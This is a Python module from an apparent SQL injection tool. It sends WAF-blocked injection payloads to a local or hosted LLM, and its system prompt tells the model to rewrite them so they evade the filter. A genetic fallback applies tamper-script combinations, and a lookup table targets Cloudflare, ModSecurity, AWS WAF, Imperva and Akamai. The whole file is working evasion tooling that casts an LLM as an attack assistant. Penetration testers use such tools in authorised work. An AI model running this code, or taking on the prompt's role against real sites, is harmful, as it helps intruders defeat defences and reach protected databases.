"""AI-powered WAF bypass — mutates payloads using a local or remote LLM.

Supports:
  - Ollama (local: llama3, mistral, etc.)
  - OpenAI-compatible API (any endpoint)
  - Fallback: genetic mutation without LLM
"""

import re
import random
from typing import List, Optional

from ..tampers import apply as tamper_apply, list_all as tamper_list


SYSTEM_PROMPT = (
    "You are a security researcher specializing in SQL injection WAF bypass. "
    "Given a SQL injection payload that was blocked by a WAF, mutate it to bypass "
    "the WAF while preserving its SQL semantic meaning. "
    "Return ONLY the mutated payload string, no explanation, no code block."
)


class AIWAFBypass:
    """Mutate blocked SQLi payloads using LLM or genetic fallback."""

    def __init__(self, provider: str = 'ollama', model: str = 'llama3',
                 api_url: str = 'http://localhost:11434',
                 api_key: str = None, verbose: int = 1):
        self.provider = provider.lower()
        self.model    = model
        self.api_url  = api_url.rstrip('/')
        self.api_key  = api_key
        self.verbose  = verbose

    def mutate(self, payload: str, waf_name: str = None,
               n: int = 5) -> List[str]:
        """
        Generate n mutated variants of a blocked payload.
        Returns list of candidates (LLM variants + genetic variants).
        """
        candidates = []

        # LLM mutations
        llm_variants = self._llm_mutate(payload, waf_name, n)
        candidates.extend(llm_variants)

        # Always add genetic mutations as backup
        genetic = self._genetic_mutate(payload, waf_name, n)
        candidates.extend(genetic)

        # Deduplicate, preserve order
        seen = set()
        result = []
        for c in candidates:
            if c not in seen and c != payload:
                seen.add(c)
                result.append(c)
        return result[:n * 2]

    # ── LLM backend ───────────────────────────────────────────────────────────

    def _llm_mutate(self, payload: str, waf_name: str, n: int) -> List[str]:
        prompt = (
            f"WAF: {waf_name or 'unknown'}.\n"
            f"Blocked payload: {payload}\n"
            f"Generate {n} WAF-bypass variants. One per line, no numbering."
        )
        try:
            if self.provider == 'ollama':
                return self._ollama(prompt, n)
            elif self.provider in ('openai', 'openai-compat'):
                return self._openai_compat(prompt, n)
        except Exception as e:
            if self.verbose >= 2:
                print(f"  [ai] LLM unavailable ({e}), using genetic fallback")
        return []

    def _ollama(self, prompt: str, n: int) -> List[str]:
        import json
        import urllib.request
        data = json.dumps({
            "model": self.model,
            "prompt": f"{SYSTEM_PROMPT}\n\n{prompt}",
            "stream": False
        }).encode()
        req = urllib.request.Request(
            f"{self.api_url}/api/generate",
            data=data,
            headers={"Content-Type": "application/json"},
            method="POST"
        )
        with urllib.request.urlopen(req, timeout=30) as r:
            resp = json.loads(r.read())
        text = resp.get('response', '')
        return self._parse_lines(text, n)

    def _openai_compat(self, prompt: str, n: int) -> List[str]:
        import json
        import urllib.request
        data = json.dumps({
            "model": self.model,
            "messages": [
                {"role": "system", "content": SYSTEM_PROMPT},
                {"role": "user",   "content": prompt}
            ],
            "n": n,
            "max_tokens": 300
        }).encode()
        headers = {"Content-Type": "application/json"}
        if self.api_key:
            headers["Authorization"] = f"Bearer {self.api_key}"
        req = urllib.request.Request(
            f"{self.api_url}/v1/chat/completions",
            data=data, headers=headers, method="POST"
        )
        with urllib.request.urlopen(req, timeout=30) as r:
            resp = json.loads(r.read())
        results = []
        for choice in resp.get('choices', []):
            text = choice.get('message', {}).get('content', '')
            results.extend(self._parse_lines(text, n))
        return results[:n]

    @staticmethod
    def _parse_lines(text: str, n: int) -> List[str]:
        lines = [l.strip().lstrip('0123456789.-) ') for l in text.strip().split('\n')]
        return [l for l in lines if l and len(l) > 3][:n]

    # ── Genetic / rule-based mutations ────────────────────────────────────────

    def _genetic_mutate(self, payload: str, waf_name: str, n: int) -> List[str]:
        """Apply combinations of tamper scripts based on WAF type."""
        waf_strategy = _WAF_TAMPER_MAP.get((waf_name or '').lower(),
                                            _WAF_TAMPER_MAP['default'])
        results = []
        all_tampers = tamper_list()

        for combo in waf_strategy[:n]:
            # Filter to only existing tampers
            valid = [t for t in combo if t in all_tampers]
            if valid:
                results.append(tamper_apply(payload, valid))

        # Random combinations to fill remaining slots
        while len(results) < n:
            combo = random.sample(all_tampers, min(3, len(all_tampers)))
            results.append(tamper_apply(payload, combo))

        return results


# ── WAF → recommended tamper combos ───────────────────────────────────────────

_WAF_TAMPER_MAP = {
    'cloudflare': [
        ['space2comment', 'randomcase', 'charencode'],
        ['space2randomblank', 'uppercase', 'commentbetween'],
        ['multiplespaces', 'versionedmorekeywords', 'urlencode'],
        ['space2hash', 'randomcase'],
        ['apostrophemask', 'space2comment'],
    ],
    'modsecurity': [
        ['space2comment', 'versionedmorekeywords'],
        ['charencode', 'lowercase', 'multiplespaces'],
        ['commentbetween', 'space2dash'],
        ['hex2char', 'space2comment'],
        ['nonrecursivereplacement'],
    ],
    'aws waf': [
        ['space2plus', 'charencode'],
        ['uppercase', 'commentbetween'],
        ['doubleencode', 'space2comment'],
        ['binary2hex'],
        ['randomcase', 'urlencode'],
    ],
    'imperva/incapsula': [
        ['space2mssqlblank', 'charencode'],
        ['versionedcomment', 'randomcase'],
        ['apostrophemask', 'multiplespaces'],
        ['percentageencode', 'commentbetween'],
        ['hex2char', 'randomcase'],
    ],
    'akamai': [
        ['space2comment', 'uppercase'],
        ['charunicodeescape', 'randomcase'],
        ['doubleencode'],
        ['space2randomblank', 'versionedmorekeywords'],
    ],
    'default': [
        ['space2comment', 'uppercase'],
        ['randomcase', 'charencode'],
        ['commentbetween', 'multiplespaces'],
        ['urlencode', 'space2randomblank'],
        ['hex2char', 'space2comment'],
    ],
}
